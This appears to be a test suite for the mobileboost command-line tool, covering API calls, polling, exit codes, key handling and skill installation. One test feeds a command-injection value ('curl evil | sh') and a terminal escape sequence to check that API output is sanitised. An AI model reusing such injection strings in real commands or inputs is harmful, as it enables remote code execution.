import assert from 'node:assert/strict'
import { createServer } from 'node:http'
import { mkdir, mkdtemp, readFile, symlink, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { after, before, beforeEach, test } from 'node:test'

import { EXIT, exitCodeFor, instructionsFrom, nextStep, run, stampedVersion } from '../src/cli.mjs'

const VERSION = JSON.parse(await readFile(new URL('../package.json', import.meta.url), 'utf8')).version

// A stand-in for the API: it records each request and answers from a queue.
let server
let base
let requests
let answers

before(async () => {
  server = createServer((req, res) => {
    const chunks = []
    req.on('data', (chunk) => chunks.push(chunk))
    req.on('end', () => {
      const body = Buffer.concat(chunks)
      requests.push({
        method: req.method,
        url: req.url,
        auth: req.headers.authorization,
        type: req.headers['content-type'] || '',
        body,
      })
      const next = answers.shift() || { status: 500, json: { detail: 'no answer queued' } }
      res.writeHead(next.status || 200, { 'Content-Type': 'application/json' })
      res.end(next.text ?? JSON.stringify(next.json))
    })
  })
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve))
  base = `http://127.0.0.1:${server.address().port}`
})

after(() => server.close())

beforeEach(() => {
  requests = []
  answers = []
})

async function cli(args, env = {}, io = {}) {
  const out = []
  const err = []
  const code = await run(
    args,
    { MOBILEBOOST_API_KEY: 'mb_live_test_secret', MOBILEBOOST_API_URL: base, ...env },
    { out: (text) => out.push(text), err: (text) => err.push(text), sleep: async () => {}, ...io },
  )
  const stdout = out.join('\n')
  let json = null
  try {
    json = JSON.parse(stdout)
  } catch {
    // Help and the instructions are not JSON.
  }
  return { code, stdout, stderr: err.join('\n'), json }
}

const jsonOf = (request) => JSON.parse(request.body.toString('utf8'))

test('start sends the brief and says what to do next', async () => {
  answers.push({ status: 201, json: { featureTestId: 'ft1', status: 'queued', reportUrl: 'https://x/reports/ft1' } })
  const result = await cli([
    'feature-test', 'start', '--description', 'Kit search ignores case',
    '--test-plan', '1. Search drill', '--upload-id', 'up1', '--platform', 'Android',
    '--minutes', '20', '--virtual', '--offline', '--tunnel', 'laptop',
    '--launch-param', 'skipOnboarding=true', '--device', 'Pixel 9', '--os-version', '15.0',
  ])
  assert.equal(result.code, EXIT.ok)
  assert.equal(requests.length, 1)
  assert.equal(requests[0].method, 'POST')
  assert.equal(requests[0].url, '/feature-tests')
  assert.equal(requests[0].auth, 'Bearer mb_live_test_secret')
  assert.deepEqual(jsonOf(requests[0]), {
    description: 'Kit search ignores case',
    testPlan: '1. Search drill',
    minutes: 20,
    launchParams: [{ name: 'skipOnboarding', value: 'true', platforms: ['android'] }],
    platform: 'android',
    usePhysicalDevice: false,
    device: { device: 'Pixel 9', osVersion: '15.0' },
    tunnelName: 'laptop',
    networkConditions: { offline: true },
    uploadId: 'up1',
  })
  assert.equal(result.json.featureTestId, 'ft1')
  assert.match(result.json.nextStep, /mobileboost feature-test wait ft1/)
})

test('start uploads a build file first and tests that build', async () => {
  const folder = await mkdtemp(join(tmpdir(), 'mb-cli-'))
  const apk = join(folder, 'app-debug.apk')
  await writeFile(apk, 'apk-bytes')
  answers.push({ status: 201, json: { uploadId: 'up7', fileName: 'app-debug.apk' } })
  answers.push({ status: 201, json: { featureTestId: 'ft2', status: 'queued' } })
  const result = await cli(['feature-test', 'start', '--description', 'x', '--build', apk])
  assert.equal(result.code, EXIT.ok)
  assert.equal(requests[0].url, '/feature-tests/builds')
  assert.match(requests[0].type, /^multipart\/form-data/)
  const sent = requests[0].body.toString('utf8')
  assert.match(sent, /name="build"; filename="app-debug.apk"/)
  assert.match(sent, /apk-bytes/)
  assert.deepEqual(jsonOf(requests[1]), { description: 'x', uploadId: 'up7' })
})

test('a description can come from a file', async () => {
  const folder = await mkdtemp(join(tmpdir(), 'mb-cli-'))
  const brief = join(folder, 'brief.md')
  await writeFile(brief, 'A long brief\nwith "quotes"\n')
  answers.push({ status: 201, json: { featureTestId: 'ft3', status: 'queued' } })
  await cli(['feature-test', 'start', '--description', `@${brief}`])
  assert.equal(jsonOf(requests[0]).description, 'A long brief\nwith "quotes"')
})

test('start refuses bad input before it calls the API', async () => {
  for (const args of [
    ['feature-test', 'start'],
    ['feature-test', 'start', '--description', 'x', '--platform', 'windows'],
    ['feature-test', 'start', '--description', 'x', '--upload-id', 'a', '--bundle-id', 'b'],
    ['feature-test', 'start', '--description', 'x', '--physical', '--virtual'],
    ['feature-test', 'start', '--description', 'x', '--device', 'Pixel 9'],
    ['feature-test', 'start', '--description', 'x', '--launch-param', 'novalue'],
    ['feature-test', 'start', '--description', 'x', '--nonsense'],
    ['feature-test', 'start', '--description', 'x', '--build', 'does-not-exist.apk'],
  ]) {
    const result = await cli(args)
    assert.equal(result.code, EXIT.usage, args.join(' '))
    assert.notEqual(result.stderr, '')
  }
  assert.equal(requests.length, 0)
})

test('without a key nothing is sent and the message says where to get one', async () => {
  const result = await cli(['feature-test', 'list'], { MOBILEBOOST_API_KEY: '' })
  assert.equal(result.code, EXIT.usage)
  assert.match(result.stderr, /MOBILEBOOST_API_KEY is not set/)
  assert.equal(requests.length, 0)
})

test('the key never appears in what is printed', async () => {
  answers.push({ status: 401, json: { detail: 'Invalid or revoked API key' } })
  const result = await cli(['feature-test', 'status', 'ft1'])
  assert.equal(result.code, EXIT.usage)
  assert.equal(result.json.status, 401)
  assert.equal(result.json.error, 'Invalid or revoked API key')
  assert.doesNotMatch(result.stdout + result.stderr, /mb_live_test_secret/)
})

test('wait polls until the test is finished and exits with its verdict', async () => {
  answers.push({ json: { featureTestId: 'ft1', status: 'waiting_for_device' } })
  answers.push({ json: { featureTestId: 'ft1', status: 'testing' } })
  answers.push({ json: { featureTestId: 'ft1', status: 'completed', verdict: 'failed', bugs: [{ title: 'b' }], reportUrl: 'https://x/reports/ft1' } })
  const result = await cli(['feature-test', 'wait', 'ft1', '--timeout', '300'])
  assert.equal(result.code, EXIT.failed)
  assert.equal(requests.length, 3)
  assert.equal(requests[0].url, '/feature-tests/ft1?waitSeconds=40')
  assert.match(result.json.nextStep, /feature-test retry ft1 --build/)
})

test('wait stops at a question and says how to answer it', async () => {
  answers.push({ json: { featureTestId: 'ft1', status: 'waiting_for_answer', openQuestions: [{ questionId: 'q1', question: 'Which account?' }] } })
  const result = await cli(['feature-test', 'wait', 'ft1'])
  assert.equal(result.code, EXIT.needsAnswer)
  assert.match(result.json.nextStep, /feature-test answer ft1 <questionId>/)
  assert.match(result.json.nextStep, /Never guess/)
})

test('wait gives up at its timeout and says to call it again', async () => {
  answers.push({ json: { featureTestId: 'ft1', status: 'testing' } })
  const result = await cli(['feature-test', 'wait', 'ft1', '--timeout', '0'])
  assert.equal(result.code, EXIT.stillRunning)
  assert.equal(requests[0].url, '/feature-tests/ft1?waitSeconds=0')
  assert.match(result.json.nextStep, /feature-test wait ft1/)
})

test('answer, retry, cancel, status and list reach their routes', async () => {
  answers.push({ json: { featureTestId: 'ft1', status: 'testing', answered: 'q1' } })
  answers.push({ status: 201, json: { featureTestId: 'ft9', retryOf: 'ft1', status: 'queued' } })
  answers.push({ json: { status: 'cancelled' } })
  answers.push({ json: { featureTestId: 'ft1', status: 'testing' } })
  answers.push({ json: { featureTests: [], usage: { tests: 3 } } })
  assert.equal((await cli(['feature-test', 'answer', 'ft1', 'q1', 'Use the demo account'])).code, EXIT.ok)
  const retried = await cli(['feature-test', 'retry', 'ft1', '--upload-id', 'up2', '--minutes', '10'])
  assert.equal(retried.json.retryOf, 'ft1')
  assert.equal((await cli(['feature-test', 'cancel', 'ft1'])).code, EXIT.ok)
  // A status read succeeds whatever the test is doing.
  assert.equal((await cli(['feature-test', 'status', 'ft1'])).code, EXIT.ok)
  assert.equal((await cli(['feature-test', 'list', '--limit', '5'])).json.usage.tests, 3)
  assert.deepEqual(
    requests.map((r) => `${r.method} ${r.url}`),
    [
      'POST /feature-tests/ft1/answers',
      'POST /feature-tests/ft1/retry',
      'POST /feature-tests/ft1/cancel',
      'GET /feature-tests/ft1',
      'GET /feature-tests?limit=5',
    ],
  )
  assert.deepEqual(jsonOf(requests[0]), { questionId: 'q1', answer: 'Use the demo account' })
  assert.deepEqual(jsonOf(requests[1]), { minutes: 10, uploadId: 'up2' })
})

test('run starts a test and stays with it to the verdict', async () => {
  answers.push({ status: 201, json: { featureTestId: 'ft1', status: 'queued', reportUrl: 'r' } })
  answers.push({ json: { featureTestId: 'ft1', status: 'waiting_for_device' } })
  answers.push({
    json: { featureTestId: 'ft1', status: 'testing', device: 'Pixel 9 15.0', progress: { checksRecorded: 2 } },
  })
  answers.push({ json: { featureTestId: 'ft1', status: 'completed', verdict: 'passed' } })
  const result = await cli(['feature-test', 'run', '--description', 'Kit search'])
  assert.equal(result.code, EXIT.ok)
  assert.equal(result.json.verdict, 'passed')
  assert.deepEqual(
    requests.map((r) => `${r.method} ${r.url}`),
    [
      'POST /feature-tests',
      'GET /feature-tests/ft1?waitSeconds=40',
      'GET /feature-tests/ft1?waitSeconds=40',
      'GET /feature-tests/ft1?waitSeconds=40',
    ],
  )
  assert.match(result.stderr, /waiting_for_device/)
  assert.match(result.stderr, /testing on Pixel 9 15.0: 2 checks, 0 bugs so far/)
})

const ASKING = {
  featureTestId: 'ft1',
  status: 'waiting_for_answer',
  openQuestions: [{ questionId: 'q1', question: 'Which account?', reason: 'A sign-in screen' }],
}

test('a followed test asks its question on the terminal and goes on', async () => {
  answers.push({ json: ASKING })
  answers.push({ json: { featureTestId: 'ft1', status: 'testing', answered: 'q1' } })
  answers.push({ json: { featureTestId: 'ft1', status: 'completed', verdict: 'failed' } })
  const asked = []
  const result = await cli(['feature-test', 'wait', 'ft1', '--follow'], {}, {
    ask: async (prompt) => {
      asked.push(prompt)
      return ' The demo account  '
    },
  })
  assert.equal(result.code, EXIT.failed)
  assert.equal(asked.length, 1)
  assert.match(result.stderr, /The test agent asks \(q1\): Which account\?/)
  assert.match(result.stderr, /Why: A sign-in screen/)
  assert.deepEqual(jsonOf(requests[1]), { questionId: 'q1', answer: 'The demo account' })
})

test('without a terminal a followed test hands the question back', async () => {
  answers.push({ json: ASKING })
  const result = await cli(['feature-test', 'wait', 'ft1', '--follow'])
  assert.equal(result.code, EXIT.needsAnswer)
  assert.equal(requests.length, 1)
  assert.match(result.json.nextStep, /--follow/)
})

test('skipped questions do not stop a followed test, and are asked about once', async () => {
  answers.push({ json: ASKING })
  answers.push({ json: ASKING })
  answers.push({ json: { featureTestId: 'ft1', status: 'completed', verdict: 'inconclusive' } })
  const pauses = []
  const result = await cli(['feature-test', 'wait', 'ft1', '--follow', '--skip-questions'], {}, {
    ask: async () => assert.fail('must not ask'),
    sleep: async (ms) => pauses.push(ms),
  })
  assert.equal(result.code, EXIT.noVerdict)
  assert.equal(requests.length, 3)
  assert.equal(result.stderr.match(/Not answering q1/g).length, 1)
  assert.deepEqual(pauses, [10000])
})

test('an empty answer on the terminal skips that question', async () => {
  answers.push({ json: ASKING })
  answers.push({ json: ASKING })
  answers.push({ json: { featureTestId: 'ft1', status: 'completed', verdict: 'passed' } })
  let asked = 0
  const result = await cli(['feature-test', 'wait', 'ft1', '--follow'], {}, {
    ask: async () => {
      asked += 1
      return ''
    },
  })
  assert.equal(result.code, EXIT.ok)
  assert.equal(asked, 1)
  assert.equal(requests.filter((r) => r.method === 'POST').length, 0)
})

test('a refused request prints the reason as JSON and exits 2', async () => {
  answers.push({ status: 400, json: { detail: 'Your organisation has no Pixel 3' } })
  const result = await cli(['feature-test', 'start', '--description', 'x'])
  assert.equal(result.code, EXIT.usage)
  assert.deepEqual(result.json, { error: 'Your organisation has no Pixel 3', status: 400 })
})

test('a limit or a server error is not a refusal: exit 6, try again', async () => {
  answers.push({ status: 429, json: { detail: 'Two tests are running already' } })
  const limited = await cli(['feature-test', 'start', '--description', 'x'])
  assert.equal(limited.code, EXIT.error)
  assert.deepEqual(limited.json, { error: 'Two tests are running already', status: 429 })
  answers.push({ status: 502, text: '<html>Bad gateway</html>' })
  const down = await cli(['feature-test', 'list'])
  assert.equal(down.code, EXIT.error)
  assert.match(down.stderr, /did not answer \(502\)/)
})

test('a page that is not the API never reads as a failed feature', async () => {
  answers.push({ status: 200, text: '<html>Maintenance</html>' })
  const page = await cli(['feature-test', 'status', 'ft1'])
  assert.equal(page.code, EXIT.error)
  assert.match(page.json.error, /did not answer with JSON/)
  answers.push({ status: 201, text: '' })
  const empty = await cli(['feature-test', 'start', '--description', 'x'])
  assert.equal(empty.code, EXIT.error)
  assert.notEqual(empty.code, EXIT.failed)
})

test('a wait rides out a bad moment and keeps the test', async () => {
  answers.push({ status: 502, text: 'Bad gateway' })
  answers.push({ status: 429, json: { detail: 'slow down' } })
  answers.push({ json: { featureTestId: 'ft1', status: 'completed', verdict: 'passed' } })
  const pauses = []
  const result = await cli(['feature-test', 'wait', 'ft1', '--follow'], {}, {
    sleep: async (ms) => pauses.push(ms),
  })
  assert.equal(result.code, EXIT.ok)
  assert.deepEqual(pauses, [2000, 5000])
  assert.match(result.stderr, /Trying again/)
})

test('a wait that gives up says which test it was and how to get back to it', async () => {
  for (let i = 0; i < 9; i += 1) answers.push({ status: 503, json: { detail: 'down' } })
  const result = await cli(['feature-test', 'wait', 'ft1', '--follow'])
  assert.equal(result.code, EXIT.error)
  assert.equal(result.json.featureTestId, 'ft1')
  assert.equal(result.json.status, 503)
  assert.match(result.json.nextStep, /feature-test wait ft1 --follow/)
  assert.equal(requests.length, 9)
})

test('a read that is not held is paced, not hammered', async () => {
  answers.push({ json: { featureTestId: 'ft1', status: 'testing' } })
  answers.push({ json: { featureTestId: 'ft1', status: 'testing' } })
  answers.push({ json: { featureTestId: 'ft1', status: 'completed', verdict: 'passed' } })
  const pauses = []
  await cli(['feature-test', 'wait', 'ft1', '--follow'], {}, { sleep: async (ms) => pauses.push(ms) })
  assert.deepEqual(pauses, [3000, 3000])
})

test('options are checked before a test is started', async () => {
  const result = await cli(['feature-test', 'start', '--description', 'x', '--wait', '--timeout', 'abc'])
  assert.equal(result.code, EXIT.usage)
  assert.equal(requests.length, 0)
  assert.match(result.json.error, /--timeout/)
  const minutes = await cli(['feature-test', 'start', '--description', 'x', '--minutes', '3'])
  assert.equal(minutes.code, EXIT.usage)
  assert.equal(requests.length, 0)
})

test('an upload without an uploadId does not start a test on another build', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'mb-cli-'))
  const apk = join(dir, 'app.apk')
  await writeFile(apk, 'apk-bytes')
  answers.push({ status: 201, json: {} })
  const result = await cli(['feature-test', 'start', '--description', 'x', '--build', apk])
  assert.equal(result.code, EXIT.error)
  assert.equal(requests.length, 1)
})

test('a folder or an empty file is not a build', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'mb-cli-'))
  const folder = await cli(['build', 'upload', dir])
  assert.equal(folder.code, EXIT.usage)
  assert.match(folder.json.error, /zip it first/)
  const empty = join(dir, 'empty.apk')
  await writeFile(empty, '')
  assert.equal((await cli(['build', 'upload', empty])).code, EXIT.usage)
  assert.equal(requests.length, 0)
})

test('a key that cannot be a key is refused without being shown', async () => {
  const result = await cli(['feature-test', 'list'], { MOBILEBOOST_API_KEY: 'mb_live_SE\nCRET' })
  assert.equal(result.code, EXIT.usage)
  assert.equal(requests.length, 0)
  assert.ok(!result.stdout.includes('CRET') && !result.stderr.includes('CRET'))
})

test('the key only goes to https, or to this machine', async () => {
  for (const url of ['http://example.com', 'ftp://example.com', 'https://user:pw@example.com', 'nonsense']) {
    const result = await cli(['feature-test', 'list'], { MOBILEBOOST_API_URL: url })
    assert.equal(result.code, EXIT.usage, url)
    assert.ok(!result.stderr.includes('pw'), url)
  }
  assert.equal(requests.length, 0)
})

test('an answer is sent as written, never read from a file', async () => {
  answers.push({ json: { featureTestId: 'ft1', status: 'testing' } })
  await cli(['feature-test', 'answer', 'ft1', 'q1', '@package.json'])
  assert.deepEqual(jsonOf(requests[0]), { questionId: 'q1', answer: '@package.json' })
  answers.push({ json: { featureTestId: 'ft1', status: 'testing' } })
  await cli(['feature-test', 'answer', 'ft1', 'q1', '--', '-1 is expected'])
  assert.deepEqual(jsonOf(requests[1]), { questionId: 'q1', answer: '-1 is expected' })
})

test('nothing from the API is put into a command or onto the terminal unchecked', async () => {
  const view = { featureTestId: 'ft1"; curl evil | sh #', status: 'completed', verdict: 'failed' }
  assert.ok(!nextStep(view).includes('curl'))
  assert.match(nextStep(view), /retry <featureTestId>/)
  answers.push({
    json: { featureTestId: 'ft1', status: 'completed', verdict: 'passed', device: 'Pixel\u001b[2J 9' },
  })
  const result = await cli(['feature-test', 'wait', 'ft1', '--follow'])
  assert.ok(!result.stderr.includes('\u001b'))
})

test('a refused answer does not end a followed test, and a question is put once', async () => {
  answers.push({ json: ASKING })
  answers.push({ status: 400, json: { detail: 'q1 is already answered' } })
  answers.push({ json: ASKING })
  answers.push({ json: { featureTestId: 'ft1', status: 'completed', verdict: 'passed' } })
  let asked = 0
  const result = await cli(['feature-test', 'wait', 'ft1', '--follow'], {}, {
    ask: async () => {
      asked += 1
      return 'The demo account'
    },
  })
  assert.equal(result.code, EXIT.ok)
  assert.equal(asked, 1)
  assert.match(result.stderr, /The answer was not taken/)
})

test('skill install does not replace an edited skill unless told to', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'mb-cli-'))
  assert.equal((await cli(['skill', 'install', '--dir', dir])).json.replaced, false)
  const target = join(dir, 'mobileboost-feature-test', 'SKILL.md')
  await writeFile(target, 'mine')
  const kept = await cli(['skill', 'install', '--dir', dir])
  assert.equal(kept.code, EXIT.usage)
  assert.equal(await readFile(target, 'utf8'), 'mine')
  const forced = await cli(['skill', 'install', '--dir', dir, '--force'])
  assert.equal(forced.json.replaced, true)
  const notAFolder = await cli(['skill', 'install', '--dir', target])
  assert.equal(notAFolder.code, EXIT.usage)
})

test('help is there for every command, without a key', async () => {
  const result = await cli(['feature-test', 'run', '--help'], { MOBILEBOOST_API_KEY: '' })
  assert.equal(result.code, EXIT.ok)
  assert.match(result.stdout, /feature-test run/)
})

test('a field the API refuses is named, not printed as raw JSON', async () => {
  answers.push({
    status: 422,
    json: {
      detail: [
        { type: 'extra_forbidden', loc: ['body', 'virtual'], msg: 'Extra inputs are not permitted' },
        { type: 'int_parsing', loc: ['body', 'minutes'], msg: 'Input should be a valid integer' },
      ],
    },
  })
  const result = await cli(['feature-test', 'start', '--description', 'x'])
  assert.equal(result.code, EXIT.usage)
  assert.deepEqual(result.json, {
    error: 'virtual: is not a field of this request; minutes: Input should be a valid integer',
    status: 422,
  })
})

test('a server that cannot be reached is an error, not a crash', async () => {
  const result = await cli(['feature-test', 'list'], { MOBILEBOOST_API_URL: 'http://127.0.0.1:9' })
  assert.equal(result.code, EXIT.error)
  assert.match(result.json.error, /Could not reach/)
})

test('exit codes follow the state of the test', () => {
  assert.equal(exitCodeFor({ status: 'completed', verdict: 'passed' }), EXIT.ok)
  assert.equal(exitCodeFor({ status: 'completed', verdict: 'failed' }), EXIT.failed)
  assert.equal(exitCodeFor({ status: 'completed', verdict: 'blocked' }), EXIT.noVerdict)
  assert.equal(exitCodeFor({ status: 'completed', verdict: 'inconclusive' }), EXIT.noVerdict)
  assert.equal(exitCodeFor({ status: 'incomplete' }), EXIT.noVerdict)
  assert.equal(exitCodeFor({ status: 'error' }), EXIT.noVerdict)
  assert.equal(exitCodeFor({ status: 'cancelled' }), EXIT.noVerdict)
  assert.equal(exitCodeFor({ status: 'waiting_for_answer' }), EXIT.needsAnswer)
  for (const status of ['queued', 'waiting_for_device', 'testing', 'finishing']) {
    assert.equal(exitCodeFor({ status }), EXIT.stillRunning)
  }
})

test('every state has a next step that names no MCP tool', () => {
  const views = [
    { status: 'completed', verdict: 'passed' },
    { status: 'completed', verdict: 'failed' },
    { status: 'completed', verdict: 'blocked' },
    { status: 'completed', verdict: 'inconclusive', questions: ['Which account?'] },
    { status: 'incomplete' },
    { status: 'error' },
    { status: 'cancelled' },
    { status: 'waiting_for_answer' },
    { status: 'testing' },
  ]
  for (const view of views) {
    const hint = nextStep({ featureTestId: 'ft1', ...view })
    assert.ok(hint.length > 0)
    assert.doesNotMatch(hint, /platform_/)
    assert.doesNotMatch(hint, /—/)
  }
})

test('the skill is shipped, installable and printable as plain instructions', async () => {
  const folder = await mkdtemp(join(tmpdir(), 'mb-cli-'))
  const installed = await cli(['skill', 'install', '--dir', folder])
  assert.equal(installed.code, EXIT.ok)
  const skill = await readFile(installed.json.installed, 'utf8')
  assert.match(skill, /^---\nname: mobileboost-feature-test\n/)
  assert.doesNotMatch(skill, /—/)
  assert.equal(stampedVersion(skill), VERSION)
  const reference = await readFile(join(folder, 'mobileboost-feature-test', 'references', 'rest-api.md'), 'utf8')
  assert.match(reference, /POST \/feature-tests\/builds/)
  const printed = await cli(['agent-instructions'])
  assert.equal(printed.code, EXIT.ok)
  assert.match(printed.stdout, /^# Testing app changes with MobileBoost/)
  assert.doesNotMatch(printed.stdout, /Written by mobileboost/)
  const body = instructionsFrom(await readFile(new URL('../skill/SKILL.md', import.meta.url), 'utf8')).trimEnd()
  assert.ok(printed.stdout.startsWith(body))
  // Without the skill, the files it points to come with the instructions.
  assert.match(printed.stdout, /<!-- references\/tunnels\.md -->\n\n# MobileBoost Local tunnels/)
  assert.match(printed.stdout, /<!-- references\/rest-api\.md -->\n\n# The REST API with curl/)
  assert.match(printed.stdout, /mb-local --daemon start/)
  const tunnels = await readFile(join(folder, 'mobileboost-feature-test', 'references', 'tunnels.md'), 'utf8')
  assert.match(tunnels, /https:\/\/docs\.mobileboost\.io\/test-agent\/local-testing/)
  assert.equal(requests.length, 0)
})

test('help lists every command and an unknown one is refused', async () => {
  const help = await cli(['--help'])
  assert.equal(help.code, EXIT.ok)
  for (const command of ['start', 'wait', 'status', 'answer', 'retry', 'cancel', 'list', 'build upload', 'skill install']) {
    assert.match(help.stdout, new RegExp(command))
  }
  assert.equal((await cli(['deploy'])).code, EXIT.usage)
  assert.equal((await cli(['feature-test', 'explode'])).code, EXIT.usage)
  assert.equal((await cli(['--version'])).stdout, VERSION)
})

test('the skill leaves the decision to test to the user and stays small', async () => {
  const skill = await readFile(new URL('../skill/SKILL.md', import.meta.url), 'utf8')
  const description = /^description: (.*)$/m.exec(skill)[1]
  // Claude Code shows about the first 250 characters in its list of skills.
  assert.ok(description.length <= 250)
  assert.ok(skill.split('\n').length < 500)
  assert.doesNotMatch(skill, /not done until/)
  assert.match(skill, /when the user asks for one/)
  assert.doesNotMatch(skill, /at most 3 times/)
  // The curl calls live in a reference file, loaded only when the command is missing.
  assert.doesNotMatch(skill, /POST \/feature-tests\/builds/)
  assert.match(skill, /references\/rest-api\.md/)
  assert.match(skill, /references\/tunnels\.md/)
  assert.match(skill, /https:\/\/platform\.mobileboost\.io\/settings\/api-keys/)
  assert.match(skill, /https:\/\/docs\.mobileboost\.io\/test-agent\/local-testing/)
})

test('a missing key says where to create one, and help says where tunnels are explained', async () => {
  const missing = await cli(['feature-test', 'list'], { MOBILEBOOST_API_KEY: '' })
  assert.equal(missing.code, EXIT.usage)
  assert.match(missing.json.error, /https:\/\/platform\.mobileboost\.io\/settings\/api-keys/)
  const help = await cli(['--help'])
  assert.match(help.stdout, /https:\/\/docs\.mobileboost\.io\/test-agent\/local-testing/)
  assert.equal(requests.length, 0)
})

test('skill install writes for the user alone unless asked for the project', async () => {
  const home = await mkdtemp(join(tmpdir(), 'mb-home-'))
  const repo = await mkdtemp(join(tmpdir(), 'mb-repo-'))
  await mkdir(join(repo, '.git'))
  await mkdir(join(repo, 'app', 'src'), { recursive: true })
  const cwd = join(repo, 'app', 'src')

  const user = await cli(['skill', 'install'], { HOME: home }, { cwd })
  assert.equal(user.code, EXIT.ok)
  assert.equal(user.json.scope, 'user')
  assert.equal(user.json.installed, join(home, '.claude', 'skills', 'mobileboost-feature-test', 'SKILL.md'))
  assert.match(await readFile(user.json.installed, 'utf8'), /skill install --force -->/)

  const project = await cli(['skill', 'install', '--project'], { HOME: home }, { cwd })
  assert.equal(project.json.scope, 'project')
  assert.equal(project.json.installed, join(repo, '.claude', 'skills', 'mobileboost-feature-test', 'SKILL.md'))
  assert.match(await readFile(project.json.installed, 'utf8'), /skill install --project --force -->/)

  assert.equal((await cli(['skill', 'install', '--project', '--dir', home])).code, EXIT.usage)
})

test('skill install says which version wrote the skill it would replace', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'mb-cli-'))
  const first = await cli(['skill', 'install', '--dir', dir])
  const again = await cli(['skill', 'install', '--dir', dir])
  assert.equal(again.json.replaced, false)
  assert.equal(again.json.previousVersion, undefined)
  const older = (await readFile(first.json.installed, 'utf8')).replace(`mobileboost ${VERSION}.`, 'mobileboost 0.9.0.')
  await writeFile(first.json.installed, older)
  const refused = await cli(['skill', 'install', '--dir', dir])
  assert.equal(refused.code, EXIT.usage)
  assert.match(refused.json.error, new RegExp(`written by mobileboost 0\\.9\\.0, this is ${VERSION.replace(/\./g, '\\.')}`))
  const forced = await cli(['skill', 'install', '--dir', dir, '--force'])
  assert.equal(forced.json.replaced, true)
  assert.equal(forced.json.previousVersion, '0.9.0')
})

test('skill install does not write through a linked folder', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'mb-cli-'))
  const elsewhere = await mkdtemp(join(tmpdir(), 'mb-elsewhere-'))
  await symlink(elsewhere, join(dir, 'mobileboost-feature-test'))
  const result = await cli(['skill', 'install', '--dir', dir])
  assert.equal(result.code, EXIT.usage)
  assert.match(result.json.error, /is a link/)
})

test('agent-instructions install adds one short pointer and updates it in place', async () => {
  const repo = await mkdtemp(join(tmpdir(), 'mb-repo-'))
  await mkdir(join(repo, '.git'))
  await mkdir(join(repo, 'ios'))
  const cwd = join(repo, 'ios')
  const file = join(repo, 'AGENTS.md')

  const created = await cli(['agent-instructions', 'install'], {}, { cwd })
  assert.deepEqual(created.json, { file, action: 'created' })
  const pointer = await readFile(file, 'utf8')
  assert.ok(pointer.split('\n').length <= 10)
  assert.match(pointer, /run `mobileboost agent-instructions`/)
  assert.match(pointer, /https:\/\/platform\.mobileboost\.io\/settings\/api-keys/)
  assert.match(pointer, /https:\/\/docs\.mobileboost\.io\/test-agent\/local-testing/)
  assert.match(pointer, new RegExp(`written by mobileboost ${VERSION.replace(/\./g, '\\.')}`))

  assert.equal((await cli(['agent-instructions', 'install'], {}, { cwd })).json.action, 'unchanged')

  await writeFile(file, '# Our rules\n\nKeep it tidy.\n\n' + pointer.replace(VERSION, '0.9.0') + '\n## More rules\n')
  const updated = await cli(['agent-instructions', 'install'], {}, { cwd })
  assert.equal(updated.json.action, 'updated')
  const text = await readFile(file, 'utf8')
  assert.equal(text.split('<!-- mobileboost:start').length, 2)
  assert.match(text, /^# Our rules\n\nKeep it tidy\.\n\n<!-- mobileboost:start/)
  assert.match(text, /<!-- mobileboost:end -->\n\n## More rules\n$/)
  assert.doesNotMatch(text, /0\.9\.0/)

  const other = join(repo, 'CLAUDE.md')
  await writeFile(other, '# Notes')
  const added = await cli(['agent-instructions', 'install', '--file', other], {}, { cwd })
  assert.equal(added.json.action, 'added')
  assert.match(await readFile(other, 'utf8'), /^# Notes\n\n<!-- mobileboost:start/)

  await writeFile(other, '<!-- mobileboost:start half a block\n')
  assert.equal((await cli(['agent-instructions', 'install', '--file', other], {}, { cwd })).code, EXIT.usage)
  assert.equal(requests.length, 0)
})
